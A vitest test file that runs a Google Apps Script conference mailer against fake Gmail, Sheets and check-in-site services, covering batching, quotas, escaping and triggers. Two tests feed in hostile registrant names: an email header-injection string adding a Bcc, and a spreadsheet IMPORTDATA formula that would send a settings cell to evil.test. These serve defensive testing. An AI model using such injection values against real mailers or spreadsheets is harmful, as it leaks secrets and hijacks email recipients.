// Runs mailer/Code.gs (the Conference Mailer Apps Script) in a Node sandbox with small stand-ins
// for the Google services it uses and a fake check-in site.

import { readFileSync } from 'node:fs';
import { randomUUID } from 'node:crypto';
import { createContext, runInContext } from 'node:vm';
import { beforeEach, describe, expect, it } from 'vitest';

// Tests run from the repository root (vitest.config.ts).
const CODE: string = readFileSync('mailer/Code.gs', 'utf8');
const KEY = 'k-123';

type Row = unknown[];

/** A sheet as a 2D array, with the range methods the script uses; formatting calls are no-ops. */
function fakeSheet(name: string) {
  const data: Row[] = [];
  const noop: any = new Proxy({}, { get: () => () => noop });
  const range = (r: number, c: number, nr = 1, nc = 1): any =>
    new Proxy(
      {
        getValues: () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => data[r - 1 + i]?.[c - 1 + j] ?? '')),
        setValues: (v: Row[]) => {
          v.forEach((row, i) => row.forEach((x, j) => ((data[r - 1 + i] ??= [])[c - 1 + j] = x)));
          return range(r, c, nr, nc);
        },
        setValue: (x: unknown) => (((data[r - 1] ??= [])[c - 1] = x), range(r, c)),
      },
      { get: (t: any, k) => (k in t ? t[k] : () => range(r, c, nr, nc)) },
    );
  return {
    name,
    data,
    getRange: range,
    getDataRange: () => range(1, 1, Math.max(data.length, 1), Math.max(1, ...data.map((d) => d.length))),
    getLastRow: () => data.length,
    appendRow: (row: Row) => data.push(row),
    setFrozenRows: () => noop,
    setColumnWidth: () => noop,
  };
}

interface Person { id: number; name: string; email: string; round: number; emailed: boolean }

/** Reads back the raw MIME message the script hands to the Gmail API. */
function parseMime(raw: string) {
  const text = Buffer.from(raw.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8');
  const sep = text.indexOf('\r\n\r\n');
  const headers: Record<string, string> = {};
  for (const line of text.slice(0, sep).split('\r\n')) {
    const i = line.indexOf(':');
    headers[line.slice(0, i).toLowerCase()] = line.slice(i + 1).trim();
  }
  const words = (v: string) => v.replace(/=\?UTF-8\?B\?([^?]*)\?=\s?/g, (_m, b) => Buffer.from(b, 'base64').toString('utf8'));
  const boundary = /boundary="([^"]+)"/.exec(headers['content-type'])![1];
  const parts: Record<string, string> = {};
  for (const chunk of text.slice(sep + 4).split('--' + boundary).slice(1, -1)) {
    const [h, b] = chunk.replace(/^\r\n/, '').split('\r\n\r\n');
    parts[/Content-Type: ([^;]+)/.exec(h)![1]] = Buffer.from(b.replace(/\s+/g, ''), 'base64').toString('utf8');
  }
  const from = headers.from === undefined ? undefined : words(headers.from);
  return {
    headers,
    to: headers.to,
    subject: words(headers.subject),
    from,
    name: from && /^"?(.*?)"?\s*<[^>]+>$/.exec(from)![1].replace(/\\(.)/g, '$1'),
    replyTo: headers['reply-to'],
    body: parts['text/plain'],
    htmlBody: parts['text/html'],
  };
}

function setup(opts: { people?: Person[] } = {}) {
  const sheets = new Map<string, ReturnType<typeof fakeSheet>>();
  const sent: any[] = [];
  const triggers: { handler: string }[] = [];
  const site = {
    people: opts.people ?? [1, 2, 3].map((id) => ({ id, name: `Person ${id}`, email: `p${id}@example.com`, round: 0, emailed: false })),
    failMark: false,
    calls: [] as string[],
  };
  const mail = { reject: new Set<string>(), quotaErrorAfter: Infinity };
  const alerts: string[] = [];
  const ui = { answer: { button: 'OK', text: '' } };

  const respond = (code: number, body: unknown) => ({ getResponseCode: () => code, getContentText: () => JSON.stringify(body) });
  const ctx: any = {
    SpreadsheetApp: {
      getActiveSpreadsheet: () => ({
        getSheetByName: (n: string) => sheets.get(n) ?? null,
        insertSheet: (n: string) => {
          const s = fakeSheet(n);
          sheets.set(n, s);
          return s;
        },
        toast: () => {},
      }),
      getUi: () => ({
        alert: (_t: string, msg: string) => (alerts.push(msg), 'OK'),
        prompt: () => ({ getSelectedButton: () => ui.answer.button, getResponseText: () => ui.answer.text }),
        ButtonSet: { OK: 'OK', OK_CANCEL: 'OK_CANCEL' },
        Button: { OK: 'OK', CANCEL: 'CANCEL' },
        createMenu: () => {
          const m: any = { addItem: () => m, addSeparator: () => m, addToUi: () => m };
          return m;
        },
      }),
    },
    Gmail: {
      Users: {
        Messages: {
          send: (resource: { raw: string }, user: string) => {
            expect(user).toBe('me');
            const m = parseMime(resource.raw);
            if (sent.length >= mail.quotaErrorAfter) throw new Error('API call to gmail.users.messages.send failed with error: Daily user sending limit exceeded.');
            if (mail.reject.has(m.to)) throw new Error('API call to gmail.users.messages.send failed with error: Invalid To header');
            sent.push(m);
          },
        },
      },
    },
    Utilities: {
      Charset: { UTF_8: 'UTF-8' },
      base64Encode: (t: string) => Buffer.from(t, 'utf8').toString('base64'),
      base64EncodeWebSafe: (t: string) => Buffer.from(t, 'utf8').toString('base64url'),
      getUuid: () => randomUUID(),
      sleep: () => {},
    },
    UrlFetchApp: {
      fetch: (url: string, o: any) => {
        const path = url.replace('https://site.test', '');
        site.calls.push(`${o.method} ${path.split('?')[0]}`);
        if (o.headers.Authorization !== `Bearer ${KEY}`) return respond(401, { error: 'Wrong API key.' });
        if (path.startsWith('/api/mailer/pending')) {
          const limit = Number(new URLSearchParams(path.split('?')[1]).get('limit'));
          const waiting = site.people.filter((p) => !p.emailed);
          return respond(200, {
            eventName: 'QUIZCON',
            remaining: waiting.length,
            people: waiting.slice(0, limit).map((p) => ({ ...p, link: `https://site.test/p/tok${p.id}`, code: String(p.id).padStart(4, '0') })),
          });
        }
        if (path === '/api/mailer/mark-sent') {
          if (site.failMark) return respond(503, { error: 'Busy' });
          const { ids } = JSON.parse(o.payload);
          let marked = 0;
          for (const p of site.people) if (ids.includes(p.id) && !p.emailed) (p.emailed = true), marked++;
          return respond(200, { marked, skipped: ids.length - marked });
        }
        return respond(404, { error: 'Not found.' });
      },
    },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
    ScriptApp: {
      getProjectTriggers: () => triggers.map((t) => ({ getHandlerFunction: () => t.handler, t })),
      deleteTrigger: (x: any) => triggers.splice(triggers.indexOf(x.t), 1),
      newTrigger: (handler: string) => ({ timeBased: () => ({ everyMinutes: () => ({ create: () => triggers.push({ handler }) }) }) }),
    },
    Session: { getEffectiveUser: () => ({ getEmail: () => 'prof@university.test' }) },
  };
  createContext(ctx);
  runInContext(CODE, ctx);
  ctx.setUpTabs_();
  const settings = sheets.get('Settings')!;
  const set = (label: string, value: unknown) => {
    const row = settings.data.find((r) => r[0] === label)!;
    row[1] = value;
  };
  set('API base URL', 'https://site.test/');
  set('API key', KEY);
  const log = () => sheets.get('Log')!.data.slice(1);
  const status = (label: string) => settings.data.find((r) => r[0] === label)?.[1];
  return { ctx, site, mail, sent, log, set, status, triggers, alerts, ui };
}

describe('Conference Mailer script', () => {
  let t: ReturnType<typeof setup>;
  beforeEach(() => {
    t = setup();
  });

  it('emails everyone waiting, logs them, marks them sent, and sends nothing on the next run', () => {
    const result = t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p2@example.com', 'p3@example.com']);
    expect(t.log().map((r) => [r[2], r[3], r[5]])).toEqual([
      ['p1@example.com', 'sent', '1:0'],
      ['p2@example.com', 'sent', '2:0'],
      ['p3@example.com', 'sent', '3:0'],
    ]);
    expect(t.site.people.every((p) => p.emailed)).toBe(true);
    expect(result).toBe('3 sent, everyone has their pass email.');
    expect(t.status('Last result')).toBe(result);

    t.ctx.sendPending();
    expect(t.sent).toHaveLength(3);
  });

  it('fills the template, escapes the HTML and makes the link clickable', () => {
    t.site.people = [{ id: 7, name: 'Ravi <b>&</b>', email: 'r@example.com', round: 0, emailed: false }];
    t.set('From name', 'QUIZCON Team');
    t.ctx.sendPending();
    const m = t.sent[0];
    expect(m.subject).toBe('Your entry pass for QUIZCON: Ravi <b>&</b>');
    expect(m.name).toBe('QUIZCON Team');
    expect(m.body).toContain('Dear Ravi <b>&</b>,');
    expect(m.body).toContain('https://site.test/p/tok7');
    expect(m.body).toContain('registration code: 0007');
    expect(m.htmlBody).toContain('Dear Ravi &lt;b&gt;&amp;&lt;/b&gt;,');
    expect(m.htmlBody).toContain('<a href="https://site.test/p/tok7">https://site.test/p/tok7</a>');
  });

  it('makes other web addresses in the body clickable too, without the full stop after them', () => {
    t.set('Body', 'Pass: {link}\nJoin the group: https://chat.whatsapp.com/AbC12?x=1&y=2. See you.');
    t.ctx.sendPending();
    const html = t.sent[0].htmlBody;
    expect(html).toContain('Pass: <a href="https://site.test/p/tok1">https://site.test/p/tok1</a><br>');
    expect(html).toContain(
      'group: <a href="https://chat.whatsapp.com/AbC12?x=1&amp;y=2">https://chat.whatsapp.com/AbC12?x=1&amp;y=2</a>. See you.',
    );
    expect(t.sent[0].body).toContain('Join the group: https://chat.whatsapp.com/AbC12?x=1&y=2. See you.');
  });

  it('never emails someone twice when the site could not be told (marks them on the next run)', () => {
    t.site.failMark = true;
    const first = t.ctx.sendPending();
    expect(t.sent).toHaveLength(3);
    expect(first).toMatch(/Nobody will get a second email/);
    expect(t.site.people.some((p) => p.emailed)).toBe(false);

    t.site.failMark = false;
    t.ctx.sendPending();
    expect(t.sent).toHaveLength(3); // no new emails
    expect(t.site.people.every((p) => p.emailed)).toBe(true);
  });

  it('sends again after "Send again" on the dashboard (new round)', () => {
    t.ctx.sendPending();
    Object.assign(t.site.people[1], { emailed: false, round: 1 });
    t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p2@example.com', 'p3@example.com', 'p2@example.com']);
    expect(t.log().at(-1)?.[5]).toBe('2:1');
  });

  it('logs a bad address once and carries on with the others', () => {
    t.mail.reject.add('p2@example.com');
    const result = t.ctx.sendPending();
    expect(t.sent.map((m) => m.to)).toEqual(['p1@example.com', 'p3@example.com']);
    expect(t.log().find((r) => r[2] === 'p2@example.com')).toMatchObject([expect.anything(), 'Person 2', 'p2@example.com', 'failed', expect.stringMatching(/Invalid To header/), '2:0']);
    expect(result).toBe('2 sent, 1 failed (see the Log tab), 1 still waiting.');
    t.ctx.sendPending();
    expect(t.log().filter((r) => r[3] === 'failed')).toHaveLength(1); // not retried every 10 minutes
  });

  it('counts its own 24-hour limit from the Log, keeps the reserve, and stops cleanly at Gmail’s limit', () => {
    t.set('Keep in reserve', 1497); // 1,500 a day less the reserve leaves 3
    t.ctx.sendTestEmail(); // a test email counts too
    expect(t.ctx.sendPending()).toBe('2 sent, 1 still waiting.');
    expect(t.ctx.sendPending()).toMatch(/^Paused: today's sending quota is used up/);
    expect(t.sent).toHaveLength(3);

    // Emails older than 24 hours no longer count.
    for (const row of t.log()) row[0] = new Date(Date.now() - 25 * 60 * 60 * 1000);
    expect(t.ctx.sendPending()).toBe('1 sent, everyone has their pass email.');

    const u = setup();
    u.mail.quotaErrorAfter = 1;
    expect(u.ctx.sendPending()).toMatch(/^Paused: Gmail's sending limit was reached \(.*Daily user sending limit exceeded\.\)\. The next run tries again\. 1 sent, 2 still waiting\.$/);
    expect(u.site.people.filter((p) => p.emailed).map((p) => p.id)).toEqual([1]);
    expect(u.log().filter((r) => r[3] === 'failed')).toHaveLength(0);
  });

  it('sends like Gmail: no From header unless a From name is set, so Gmail adds the account name', () => {
    t.ctx.sendPending();
    expect(t.sent[0].from).toBeUndefined();
    expect(t.sent[0].headers['mime-version']).toBe('1.0');

    const u = setup();
    u.set('From name', 'QUIZCON, "Team"');
    u.set('Reply-to', 'desk@university.test');
    u.ctx.sendPending();
    expect(u.sent[0].headers.from).toBe('"QUIZCON, \\"Team\\"" <prof@university.test>');
    expect(u.sent[0].name).toBe('QUIZCON, "Team"');
    expect(u.sent[0].replyTo).toBe('desk@university.test');
  });

  it('encodes non-English text and keeps registrant names out of other headers', () => {
    t.site.people = [{ id: 4, name: 'Mitali Shah\r\nBcc: x@evil.test', email: 'm@example.com', round: 0, emailed: false }];
    t.set('Subject', 'પ્રવેશ પાસ – {event}: {name}');
    t.set('From name', 'ક્વિઝકોન');
    t.set('Body', 'નમસ્તે {name} – {link}');
    t.ctx.sendPending();
    const m = t.sent[0];
    expect(m.headers.bcc).toBeUndefined();
    expect(m.subject).toBe('પ્રવેશ પાસ – QUIZCON: Mitali Shah Bcc: x@evil.test');
    expect(m.name).toBe('ક્વિઝકોન');
    expect(m.body).toBe('નમસ્તે Mitali Shah\r\nBcc: x@evil.test – https://site.test/p/tok4');
    expect(Object.keys(m.headers)).toEqual(['from', 'to', 'subject', 'mime-version', 'content-type']);
  });

  it('will not send until the Gmail service is switched on in appsscript.json', () => {
    delete t.ctx.Gmail;
    expect(t.ctx.sendPending()).toMatch(/^Not sending\. The Gmail service is off/);
    expect(t.log()).toHaveLength(0);
  });

  it('respects Emails per run', () => {
    t.set('Emails per run', 2);
    t.ctx.sendPending();
    expect(t.sent).toHaveLength(2);
  });

  it('stores registrant text as text, never as a formula', () => {
    t.site.people = [{ id: 9, name: '=IMPORTDATA("https://evil.test/?k="&Settings!B3)', email: 'x@example.com', round: 0, emailed: false }];
    t.ctx.sendPending();
    expect(t.log()[0][1]).toBe('\'=IMPORTDATA("https://evil.test/?k="&Settings!B3)');
  });

  it('does not send with missing settings or a wrong key', () => {
    t.set('API key', '');
    expect(t.ctx.sendPending()).toBe('Not sending. API key is empty.');
    t.set('API key', 'wrong');
    expect(t.ctx.sendPending()).toMatch(/did not accept the API key/);
    t.set('API key', KEY);
    t.set('Body', 'No link here');
    expect(t.ctx.sendPending()).toBe('Not sending. Body must contain {link}.');
    expect(t.sent).toHaveLength(0);
  });

  it('test email goes only to the owner and marks nobody', () => {
    t.ctx.sendTestEmail();
    expect(t.sent).toHaveLength(1);
    expect(t.sent[0]).toMatchObject({ to: 'prof@university.test', subject: 'Your entry pass for QUIZCON: Person 1' });
    expect(t.sent[0].body).toContain('https://site.test/p/tok1');
    expect(t.site.people.some((p) => p.emailed)).toBe(false);
    expect(t.alerts[0]).toMatch(/3 people are waiting/);
  });

  it('test email to another address goes only there; a typo or Cancel sends nothing', () => {
    t.ui.answer = { button: 'CANCEL', text: 'me@gmail.com' };
    t.ctx.sendTestEmailTo();
    t.ui.answer = { button: 'OK', text: 'not an address' };
    t.ctx.sendTestEmailTo();
    expect(t.sent).toHaveLength(0);
    expect(t.alerts[0]).toMatch(/is not an email address. Nothing was sent/);

    t.ui.answer = { button: 'OK', text: '  me@gmail.com ' };
    t.ctx.sendTestEmailTo();
    expect(t.sent).toHaveLength(1);
    expect(t.sent[0]).toMatchObject({ to: 'me@gmail.com', subject: 'Your entry pass for QUIZCON: Person 1' });
    expect(t.site.people.some((p) => p.emailed)).toBe(false);
    expect(t.log().at(-1)?.slice(2, 4)).toEqual(['me@gmail.com', 'test']);
  });

  it('Start installs one 10-minute trigger and sends the first batch; Stop removes it', () => {
    t.ctx.startSending();
    t.ctx.startSending();
    expect(t.triggers).toEqual([{ handler: 'sendPending' }]);
    expect(t.sent).toHaveLength(3);
    expect(t.status('Sending')).toBe('On, every 10 minutes');
    t.ctx.stopSending();
    expect(t.triggers).toEqual([]);
    expect(t.status('Sending')).toBe('Off');
  });
});
